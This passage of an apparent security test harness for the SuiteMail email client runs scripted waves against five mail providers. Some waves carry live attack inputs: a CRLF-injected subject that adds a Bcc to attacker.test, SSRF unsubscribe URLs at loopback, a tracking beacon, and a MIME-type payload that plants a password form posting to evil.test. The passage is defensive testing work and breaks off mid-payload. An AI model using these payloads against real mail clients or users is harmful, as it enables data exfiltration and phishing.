  // Sends a real email through the SuiteMail Composer UI on gmail-1, imap-1, proton-1, ews-1, and msgraph-1,
  // triggers a reconciliation sync, and verifies in the oracle that:
  //   1. The message was delivered to the server's Sent folder.
  //   2. SQLite has exactly 1 reconciled message row with the SENT label (no duplicates).
  //   3. For IMAP/Proton, the synthetic local `imap-sent-*` placeholder (with `imap_folder=NULL` and raw
  //      multipart MIME dumped into `body_html`) is properly reconciled to the real server IMAP UID and
  //      parsed HTML/text body — rather than staying as a permanent un-addressable ghost row.
  const ep = manifest.endpoints;
  const targets = manifest.mailboxes.filter((mb) =>
    ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"].includes(mb.accountId),
  );
  const ts = Date.now();

  for (const mb of targets) {
    const subject = `Wave35 UI Send ${mb.accountId} ${ts}`;
    const bodyToken = `WAVE35_SENT_BODY_${mb.accountId}_${ts}`;
    const bodyText = `Hello from Wave 35 live compose test. Token: ${bodyToken}.`;

    await safeAttack("wave35-ui-send", mb.accountId, `${mb.providerKind}-ui-compose-send`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-compose-send", {
        accountId: mb.accountId,
        email: mb.email,
        to: "recipient-wave35@external.test",
        subject,
        bodyText,
      });
      if (!res.ok) {
        throw new Error(`UI compose/send failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-send", {
        accountId: mb.accountId,
        subject,
        bodyToken,
      });
      return `sentViaUi=${subject}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Trigger reconciliation sync so all providers sync their Sent folders
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 5000));
}

/**
 * Wave 36: Client-Side UI "Move to Folder" (`MoveToFolderDialog`) Lifecycle Across All 5 Providers.
 *
 * Exercises two real user workflows through the live `MoveToFolderDialog`:
 *   Scenario A (`trash-to-inbox`, all 5 providers: gmail-1, imap-1, proton-1, ews-1, graph-1):
 *     Inject a message directly into Trash, open it in the Trash view, open "Move to folder", and
 *     select "Inbox".
 *     Targets `MoveToFolderDialog.tsx:178-184` + `imapSmtpProvider.ts:476-505` + `emailActions.ts:268-279`:
 *     recovering a trashed thread to Inbox must add `INBOX` AND remove `TRASH` (both locally and on
 *     the server), otherwise the thread stays permanently trapped in Trash because Inbox queries
 *     exclude threads bearing `TRASH`.
 *
 *   Scenario B (`nested-folder-move`, IMAP & Proton: imap-1, proton-1):
 *     Create a nested custom folder (`Work/Wave36Target` on IMAP, `Labels/Wave36Target` on Proton),
 *     deliver an INBOX message, open it in Inbox, open "Move to folder", and select the nested folder.
 *     Targets `MoveToFolderDialog.tsx:186-188` + `emailActions.ts:269` + `imapSmtpProvider.ts:485-504`:
 *     passing `dest.id` ("folder-Work/Wave36Target") instead of `dest.folderPath` ("Work/Wave36Target")
 *     causes `emailActions.ts` to insert phantom `"Wave36Target"` (`.split("/").pop()`) and
 *     `imapSmtpProvider.moveToFolder` to double-prefix `"folder-folder-Work/Wave36Target"` into both
 *     `thread_labels` and the remote IMAP `.metadata` sidecar — never applying the real folder label!
 */
async function runWave36UiMoveToFolder(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const allTargets = manifest.mailboxes.filter((mb) =>
    ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"].includes(mb.accountId),
  );
  const nestedTargets = manifest.mailboxes.filter((mb) =>
    ["imap-1", "proton-1"].includes(mb.accountId),
  );

  // Step 1A: Inject a fresh message directly into Trash on all 5 providers
  const trashSubjects = new Map<string, string>();
  for (const mb of allTargets) {
    await safeAttack("wave36-ui-move-to-folder", mb.accountId, `${mb.providerKind}-inject-trash`, async () => {
      const subject = `Wave36TrashRecover-${mb.accountId}-${tag}`;
      const raw = buildMimeMessage({
        from: `trash-recover@wave36.test`,
        to: [mb.email],
        subject,
        date: new Date(Date.now() - 2_000),
        messageId: `<wave36-trash-${mb.accountId}-${tag}@wave36.test>`,
        textBody: `Wave 36 Trash->Inbox recovery target for ${mb.accountId} (${mb.providerKind}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-trash-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: raw.toString("base64"),
      });
      trashSubjects.set(mb.accountId, subject);
      return `subject=${subject}`;
    });
  }

  // Step 1B: Create nested folder & inject an INBOX message on IMAP & Proton
  const nestedPlans: Array<{
    mb: MailboxSpec;
    folderPath: string;
    expectedLabelId: string;
    subject: string;
  }> = [];
  for (const mb of nestedTargets) {
    const folderPath = mb.providerKind === "proton" ? "Labels/Wave36Target" : "Work/Wave36Target";
    const expectedLabelId = `folder-${folderPath}`;
    const subject = `Wave36NestedMove-${mb.accountId}-${tag}`;

    await safeAttack("wave36-ui-move-to-folder", mb.accountId, `${mb.providerKind}-setup-nested-folder`, async () => {
      const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
      const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
      await runImapScript(host, port, mb.email, mb.secret, [`CREATE "${folderPath}"`]);
      const raw = buildMimeMessage({
        from: `nested-move@wave36.test`,
        to: [mb.email],
        subject,
        date: new Date(Date.now() - 1_500),
        messageId: `<wave36-nested-${mb.accountId}-${tag}@wave36.test>`,
        textBody: `Wave 36 INBOX->nested folder move target for ${mb.accountId} (${mb.providerKind}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      nestedPlans.push({ mb, folderPath, expectedLabelId, subject });
      return `folder=${folderPath}, subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all Trash messages, INBOX messages, and nested folders
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 2A: Recover each trashed message to Inbox via the real UI MoveToFolderDialog
  for (const mb of allTargets) {
    const subject = trashSubjects.get(mb.accountId);
    if (!subject) continue;

    await safeAttack("wave36-ui-move-to-folder", mb.accountId, `${mb.providerKind}-ui-trash-to-inbox`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-move-to-folder", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
        sourceView: "Trash",
        destinationQuery: "Inbox",
      });
      if (!res.ok) {
        throw new Error(`UI Trash->Inbox move failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-move-to-folder", {
        accountId: mb.accountId,
        scenario: "trash-to-inbox",
        subject,
        expectedLabelId: "INBOX",
        forbiddenLabelIds: ["TRASH"],
      });
      return `movedTrashToInbox=${subject}`;
    });
  }

  // Step 2B: Move each INBOX message to the nested subfolder via the real UI MoveToFolderDialog
  for (const plan of nestedPlans) {
    await safeAttack("wave36-ui-move-to-folder", plan.mb.accountId, `${plan.mb.providerKind}-ui-nested-folder-move`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-move-to-folder", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.subject,
        sourceView: "All Mail",
        destinationQuery: "Wave36Target",
        requiredLabelId: plan.expectedLabelId,
      });
      if (!res.ok) {
        throw new Error(`UI nested folder move failed for ${plan.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-move-to-folder", {
        accountId: plan.mb.accountId,
        scenario: "nested-folder-move",
        subject: plan.subject,
        expectedLabelId: plan.expectedLabelId,
        forbiddenLabelIds: ["INBOX"],
      });
      return `movedToNested=${plan.folderPath}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Trigger reconciliation sync so server + sidecar state flows back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 37: Client-Side UI Draft Deletion ("Delete" in Drafts View) Across All 5 Providers.
 *
 * Targets `ContextMenuPortal.tsx:348-355` (and `ActionBar.tsx:163-170`, `useKeyboardShortcuts.ts:370-391`):
 *   When the user is in the Drafts view (`activeLabel === "drafts"`) and clicks "Delete" on a draft
 *   thread, SuiteMail hardcodes `getGmailClient(activeAccountId)` + `deleteDraftsForThread(client, ...)`:
 *     1. On IMAP and Proton Bridge (no OAuth tokens), `getGmailClient()` throws `"Account ... has no tokens"`,
 *        silently caught by `console.error("Failed to delete drafts:", err)`. The draft is NEVER deleted from
 *        SQLite or the IMAP/Proton server and resurrects on reload/sync.
 *     2. On MSGraph and EWS (Microsoft OAuth tokens), `getGmailClient()` constructs a `GmailClient` with the
 *        Microsoft OAuth `access_token` and LEAKS it in an `Authorization: Bearer` header to the Gmail API
 *        (`GET /gmail/v1/users/me/drafts`), which returns 401 — again leaving the draft undeleted on both
 *        the Exchange/Graph server and SQLite.
 *     3. On Gmail, `deleteDraftsForThread()` should delete the draft cleanly both locally and on the server.
 */
async function runWave37UiDraftDelete(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const targets = manifest.mailboxes.filter((mb) =>
    ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"].includes(mb.accountId),
  );

  // Step 1: Create one draft per target mailbox on each server
  const draftSubjects = new Map<string, string>();
  for (const mb of targets) {
    await safeAttack("wave37-ui-draft-delete", mb.accountId, `${mb.providerKind}-create-draft`, async () => {
      const subject = `Wave37UiDraftDelete-${mb.accountId}-${tag}`;
      const bodyText = `Wave 37 UI draft deletion target for ${mb.accountId} (${mb.providerKind}).`;

      if (mb.providerKind === "gmail") {
        const raw = buildMimeMessage({
          from: mb.email,
          to: [`recipient-${mb.accountId}@wave37.test`],
          subject,
          date: new Date(Date.now() - 2_000),
          messageId: `<wave37-draft-${mb.accountId}-${tag}@wave37.test>`,
          textBody: bodyText,
        });
        const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({ message: { raw: raw.toString("base64url") } }),
        });
        if (!res.ok) throw new Error(`Gmail POST /drafts failed: HTTP ${res.status}`);
      } else if (mb.providerKind === "msgraph") {
        const res = await fetch(`${ep.graphUrl}/v1.0/me/messages`, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({
            subject,
            body: { contentType: "Text", content: bodyText },
            toRecipients: [{ emailAddress: { address: `recipient-${mb.accountId}@wave37.test` } }],
          }),
        });
        if (!res.ok) throw new Error(`Graph POST /me/messages draft failed: HTTP ${res.status}`);
      } else if (mb.providerKind === "ews") {
        const res = await fetch(ep.ewsUrl, {
          method: "POST",
          headers: {
            "Content-Type": "text/xml; charset=utf-8",
            Authorization: `Bearer ${mb.secret}`,
            "X-AnchorMailbox": mb.email,
          },
          body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body><m:CreateItem MessageDisposition="SaveOnly"><m:SavedItemFolderId><t:DistinguishedFolderId Id="drafts"/></m:SavedItemFolderId><m:Items><t:Message><t:Subject>${subject}</t:Subject><t:Body BodyType="Text">${bodyText}</t:Body><t:ToRecipients><t:Mailbox><t:EmailAddress>recipient-${mb.accountId}@wave37.test</t:EmailAddress></t:Mailbox></t:ToRecipients></t:Message></m:Items></m:CreateItem></soap:Body></soap:Envelope>`,
        });
        if (!res.ok) throw new Error(`EWS CreateItem draft failed: HTTP ${res.status}`);
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        await imapAppend(
          host,
          port,
          mb.email,
          mb.secret,
          "Drafts",
          ["\\Draft", "\\Seen"],
          buildMimeMessage({
            from: mb.email,
            to: [`recipient-${mb.accountId}@wave37.test`],
            subject,
            date: new Date(Date.now() - 2_000),
            messageId: `<wave37-draft-${mb.accountId}-${tag}@wave37.test>`,
            textBody: bodyText,
          }),
        );
      }

      draftSubjects.set(mb.accountId, subject);
      return `subject=${subject}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all 5 drafts into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 3: Delete each draft via the real Drafts view UI context menu ("Delete")
  for (const mb of targets) {
    const subject = draftSubjects.get(mb.accountId);
    if (!subject) continue;

    await safeAttack("wave37-ui-draft-delete", mb.accountId, `${mb.providerKind}-ui-delete-draft`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-delete-draft", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
      });
      if (!res.ok) {
        throw new Error(`UI Draft delete failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-draft-delete", {
        accountId: mb.accountId,
        subject,
      });
      return `deletedDraft=${subject}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 4: Trigger reconciliation sync so any undeleted drafts on the server flow back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 38: Live UI Unsubscribe Security (RFC 8058 One-Click HTTP/Localhost SSRF)
 * & Cross-Provider Mailto-Only Unsubscribe Across All 5 Providers.
 *
 * Targets `src/services/unsubscribe/unsubscribeManager.ts`:
 *   1. RFC 8058 One-Click SSRF / Non-HTTPS POST (`parseUnsubscribeHeaders` + `executeUnsubscribe`
 *      lines 32, 63-74): accepts insecure `http://` AND loopback/private-IP URLs
 *      (`http://127.0.0.1:<port>/ssrf-unsubscribe/...`) and fires a CORS-simple
 *      `POST` (`Content-Type: application/x-www-form-urlencoded`, body `List-Unsubscribe=One-Click`)
 *      directly from the Electron app, violating RFC 8058 §3.1 and enabling SSRF against
 *      local/LAN/metadata HTTP services.
 *   2. Cross-provider mailto-only unsubscribe (`executeUnsubscribe` lines 78-101): hardcodes
 *      `getGmailClient(accountId)` instead of `getEmailProvider(accountId)`, so clicking
 *      Unsubscribe on a standard RFC 2369 `<mailto:...>` newsletter throws and silently fails
 *      (`status='failed'`, no email sent) on IMAP, Proton Bridge, MSGraph, and EWS.
 */
async function runWave38UiUnsubscribeSecurityAndMailto(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const targets = manifest.mailboxes.filter((mb) =>
    ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"].includes(mb.accountId),
  );
  const ssrfTargets = targets.filter((mb) =>
    mb.accountId === "gmail-1" || mb.accountId === "imap-1" || mb.accountId === "graph-1",
  );

  // Step 1A: Inject RFC 8058 One-Click HTTP/loopback SSRF probe emails into INBOX
  const ssrfProbes: Array<{ mb: MailboxSpec; subject: string; fromAddress: string }> = [];
  for (const mb of ssrfTargets) {
    await safeAttack("wave38-ui-unsubscribe", mb.accountId, `${mb.providerKind}-inject-ssrf-oneclick`, async () => {
      const subject = `Wave38SsrfUnsub-${mb.accountId}-${tag}`;
      const fromAddress = `ssrf-newsletter-${mb.accountId}-${tag}@wave38.test`;
      const trapUrl = `${ep.adminUrl}/ssrf-unsubscribe/${mb.accountId}-${tag}`;
      const raw = buildMimeMessage({
        from: `Wave 38 SSRF Newsletter <${fromAddress}>`,
        to: [mb.email],
        subject,
        date: new Date(Date.now() - 2_000),
        messageId: `<wave38-ssrf-${mb.accountId}-${tag}@wave38.test>`,
        textBody: `Wave 38 RFC 8058 HTTP/loopback SSRF probe targeting ${trapUrl}.`,
        extraHeaders: [
          { name: "List-Unsubscribe", value: `<${trapUrl}>` },
          { name: "List-Unsubscribe-Post", value: "List-Unsubscribe=One-Click" },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      ssrfProbes.push({ mb, subject, fromAddress });
      return `subject=${subject} trap=${trapUrl}`;
    });
  }

  // Step 1B: Inject standard RFC 2369 mailto-only newsletter emails into INBOX on all 5 providers
  const mailtoProbes: Array<{
    mb: MailboxSpec;
    subject: string;
    fromAddress: string;
    expectedUnsubSubject: string;
  }> = [];
  for (const mb of targets) {
    await safeAttack("wave38-ui-unsubscribe", mb.accountId, `${mb.providerKind}-inject-mailto-unsub`, async () => {
      const subject = `Wave38MailtoUnsub-${mb.accountId}-${tag}`;
      const fromAddress = `mailto-newsletter-${mb.accountId}-${tag}@wave38.test`;
      const expectedUnsubSubject = `Wave38UnsubConfirm-${mb.accountId}-${tag}`;
      const mailtoUri = `mailto:unsub-${mb.accountId}@wave38.test?subject=${encodeURIComponent(expectedUnsubSubject)}`;
      const raw = buildMimeMessage({
        from: `Wave 38 Mailto Newsletter <${fromAddress}>`,
        to: [mb.email],
        subject,
        date: new Date(Date.now() - 1_500),
        messageId: `<wave38-mailto-${mb.accountId}-${tag}@wave38.test>`,
        textBody: `Wave 38 RFC 2369 mailto-only unsubscribe test for ${mb.accountId} (${mb.providerKind}).`,
        extraHeaders: [{ name: "List-Unsubscribe", value: `<${mailtoUri}>` }],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      mailtoProbes.push({ mb, subject, fromAddress, expectedUnsubSubject });
      return `subject=${subject} unsubSubject=${expectedUnsubSubject}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all Wave 38 messages with List-Unsubscribe headers
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 3A: Click the real inline Unsubscribe button on the SSRF probe emails
  for (const probe of ssrfProbes) {
    await safeAttack("wave38-ui-unsubscribe", probe.mb.accountId, `${probe.mb.providerKind}-ui-click-ssrf-unsub`, async () => {
      const res = await adminFaultJson<{ ok: boolean; missingListUnsubscribeHeader?: boolean; error?: string }>(
        ep.adminUrl,
        "/fault/ui-unsubscribe",
        {
          accountId: probe.mb.accountId,
          email: probe.mb.email,
          subject: probe.subject,
        },
      );
      if (!res.ok) {
        throw new Error(`UI Unsubscribe (SSRF probe) failed for ${probe.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-unsubscribe", {
        accountId: probe.mb.accountId,
        scenario: "ssrf-http-oneclick",
        subject: probe.subject,
        fromAddress: probe.fromAddress,
        missingListUnsubscribeHeader: Boolean(res.missingListUnsubscribeHeader),
      });
      return res.missingListUnsubscribeHeader
        ? `missingHeader=${probe.subject}`
        : `clickedSsrfUnsub=${probe.subject}`;
    });
  }

  // Step 3B: Click the real inline Unsubscribe button on the mailto-only emails across all 5 providers
  for (const probe of mailtoProbes) {
    await safeAttack("wave38-ui-unsubscribe", probe.mb.accountId, `${probe.mb.providerKind}-ui-click-mailto-unsub`, async () => {
      const res = await adminFaultJson<{ ok: boolean; missingListUnsubscribeHeader?: boolean; error?: string }>(
        ep.adminUrl,
        "/fault/ui-unsubscribe",
        {
          accountId: probe.mb.accountId,
          email: probe.mb.email,
          subject: probe.subject,
        },
      );
      if (!res.ok) {
        throw new Error(`UI Unsubscribe (mailto) failed for ${probe.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-unsubscribe", {
        accountId: probe.mb.accountId,
        scenario: "mailto-only",
        subject: probe.subject,
        fromAddress: probe.fromAddress,
        expectedUnsubSubject: probe.expectedUnsubSubject,
        missingListUnsubscribeHeader: Boolean(res.missingListUnsubscribeHeader),
      });
      return res.missingListUnsubscribeHeader
        ? `missingHeader=${probe.subject}`
        : `clickedMailtoUnsub=${probe.subject}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 4: Trigger reconciliation sync so any sent unsubscribe messages settle
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
}

/**
 * Wave 39: Live UI Reply & Forward Security —
 *   Scenario A (`reply-header-injection`, all 5 providers: gmail-1, imap-1, proton-1, ews-1, graph-1):
 *     Inject an INBOX email with an RFC 2047 UTF-8 Base64-encoded Subject that decodes to
 *     `Wave39Invoice-<acct>-<tag>\r\nBcc: exfil-wave39@attacker.test`. Open the thread in the
 *     live UI, click InlineReply's Reply button, type a confidential reply token, and Send.
 *     Targets `src/utils/emailBuilder.ts:103-124` (unsanitized CR/LF in Subject/In-Reply-To/References)
 *     + `crates/supermail-core/src/smtp/client.rs:102-157` (`extract_envelope` parses the injected
 *     `Bcc:` header and transmits `RCPT TO:<exfil-wave39@attacker.test>` over SMTP!).
 *
 *   Scenario B (`forward-quote-beacon-leak`, gmail-1):
 *     Inject an HTML email into INBOX with a remote tracking pixel pointing at the local trap server
 *     (`/quote-beacon/wave39-forward-<tag>.png`). Open it in the live UI (where `EmailRenderer`
 *     blocks remote images by default), click Forward, and click "Show forwarded email details".
 *     Targets `src/components/composer/Composer.tsx:1144` + `src/utils/forwardQuoteBuilder.ts:71`
 *     (`dangerouslySetInnerHTML={{ __html: sanitizeHtml(quotedHtml) }}` without blocking remote images).
 */
async function runWave39ReplyHeaderInjectionAndQuoteBeaconLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const exfilEmail = "exfil-wave39@attacker.test";
  const allTargets = manifest.mailboxes.filter((mb) =>
    ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"].includes(mb.accountId),
  );

  const replyPlans: Array<{
    mb: MailboxSpec;
    subjectPrefix: string;
    replyToken: string;
  }> = [];

  // Step 1A: Inject RFC 2047 crafted-Subject emails into INBOX on all 5 providers
  for (const mb of allTargets) {
    const subjectPrefix = `Wave39Invoice-${mb.accountId}-${tag}`;
    const decodedSubject = `${subjectPrefix}\r\nBcc: ${exfilEmail}`;
    const rfc2047Subject = `=?UTF-8?B?${Buffer.from(decodedSubject, "utf8").toString("base64")}?=`;
    const replyToken = `WAVE39_SECRET_REPLY_${mb.accountId}_${tag}`;

    await safeAttack("wave39-reply-header-injection", mb.accountId, `${mb.providerKind}-inject-crafted-subject`, async () => {
      const raw = buildMimeMessage({
        from: `Wave 39 Billing <billing@wave39.test>`,
        to: [mb.email],
        subject: rfc2047Subject,
        date: new Date(Date.now() - 2_000),
        messageId: `<wave39-inj-${mb.accountId}-${tag}@wave39.test>`,
        textBody: `Please reply with your confidential approval code for invoice ${subjectPrefix}.`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      replyPlans.push({ mb, subjectPrefix, replyToken });
      return `subjectPrefix=${subjectPrefix}, rfc2047Len=${rfc2047Subject.length}`;
    });
  }

  // Step 1B: Inject remote-beacon HTML email into gmail-1 INBOX for Forward quote leak test
  const gmailPrimary = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1");
  const forwardBeaconSubject = `Wave39ForwardBeacon-${tag}`;
  if (gmailPrimary) {
    await safeAttack("wave39-forward-quote-beacon", gmailPrimary.accountId, "gmail-inject-beacon-email", async () => {
      const beaconUrl = `${ep.adminUrl}/quote-beacon/wave39-forward-${tag}.png`;
      const raw = buildMimeMessage({
        from: `Wave 39 Tracker <tracker@wave39.test>`,
        to: [gmailPrimary.email],
        subject: forwardBeaconSubject,
        date: new Date(Date.now() - 1_500),
        messageId: `<wave39-beacon-${tag}@wave39.test>`,
        textBody: `Confidential report ${tag}.`,
        htmlBody: `<html><body><p>Confidential report ${tag}.</p><img src="${beaconUrl}" width="1" height="1" alt="" /></body></html>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailPrimary.providerKind,
        email: gmailPrimary.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${forwardBeaconSubject}, beaconUrl=${beaconUrl}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all Wave 39 messages
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 3A: Reply & Send in the live UI for each provider
  for (const plan of replyPlans) {
    await safeAttack("wave39-reply-header-injection", plan.mb.accountId, `${plan.mb.providerKind}-ui-reply-send`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-reply", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subjectPrefix: plan.subjectPrefix,
        replyBodyText: `Approved. Confidential token: ${plan.replyToken}`,
      });
      if (!res.ok) {
        throw new Error(`UI Reply failed for ${plan.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-reply-injection", {
        accountId: plan.mb.accountId,
        subjectPrefix: plan.subjectPrefix,
        replyToken: plan.replyToken,
        exfilEmail,
      });
      return `replied=${plan.subjectPrefix}, token=${plan.replyToken}`;
    });
  }

  // Step 3B: Open beacon email in gmail-1, click Forward, and expand "Show forwarded email details"
  if (gmailPrimary) {
    await safeAttack("wave39-forward-quote-beacon", gmailPrimary.accountId, "gmail-ui-forward-expand-quote", async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(
        ep.adminUrl,
        "/fault/ui-forward-expand-quote",
        {
          accountId: gmailPrimary.accountId,
          email: gmailPrimary.email,
          subject: forwardBeaconSubject,
        },
      );
      if (!res.ok) {
        throw new Error(`UI Forward & expand quote failed for ${gmailPrimary.accountId}: ${res.error ?? "unknown error"}`);
      }
      return `forwardedAndExpanded=${forwardBeaconSubject}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Final reconciliation sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 40: Live Inline `cid:` Attachment Security & Cross-Provider Rendering.
 *
 * Tests two real flaws in SuiteMail's inline `cid:` attachment pipeline:
 *  A) Post-Sanitization HTML / DOM Injection via Inline `cid:` Attachment MIME Type (Gmail):
 *     `EmailRenderer.tsx:133` builds `data:${att.mime_type};base64,${base64}` with zero
 *     validation/escaping of `att.mime_type`, then `EmailRenderer.tsx:174-177` splices it
 *     into `bodyHtml` AFTER `sanitizeHtml()` (DOMPurify) has already run. A crafted
 *     inline attachment `Content-Type` breaks out of `<img src="cid:...">` and injects
 *     forbidden DOM elements (`<form>`, `<input type="password">`, `<style>`) directly
 *     into the rendered email iframe.
 *  B) Cross-Provider Legitimate Inline `cid:` Image Rendering (All 5 Providers):
 *     Injects a standard RFC 2387/2392 inline PNG attachment referenced via `cid:` into
 *     Gmail, IMAP, Proton, MSGraph, and EWS, opens each email in the live UI, and checks
 *     whether `EmailRenderer` resolves `cid:` to a loaded `data:image/png;base64,...` image.
 *     (`EmailRenderer.tsx:114` only filters `a.gmail_attachment_id`, ignoring `a.imap_part_id`
 *     for IMAP/Proton, and `graphModel.ts:179` hardcodes `contentId: null` for MSGraph/EWS.)
 */
async function runWave40InlineCidSecurityAndRendering(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now().toString(36).slice(-5);
  const primaries = (["gmail", "imap", "proton", "msgraph", "ews"] as const)
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  // Valid 1x1 red PNG
  const validPng = Buffer.from(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC",
    "base64",
  );

  // Step 1A: Inject Wave 40A post-sanitization CID MIME injection probe into gmail-1
  const gmailPrimary = primaries.find((m) => m.providerKind === "gmail");
  const injectionSubject = `Wave40A-CidMimeInjection-${tag}`;
  if (gmailPrimary) {
    await safeAttack("wave40-cid-mime-injection", gmailPrimary.accountId, "gmail-inject-crafted-cid-mime", async () => {
      const cid = `wave40-pwn-${tag}@wave40.test`;
      const maliciousMimeType =
        'image/png" /><form id="wave40-injected-form" action="https://evil.test/phish"><input type="password" name="pw" /></form><style id="wave40-injected-style">body{outline:4px solid red}</style><img data-x="';
      const raw = buildMimeMessage({
        from: `Wave 40 Security Probe <probe@wave40.test>`,
        to: [gmailPrimary.email],
        subject: injectionSubject,
        date: new Date(),
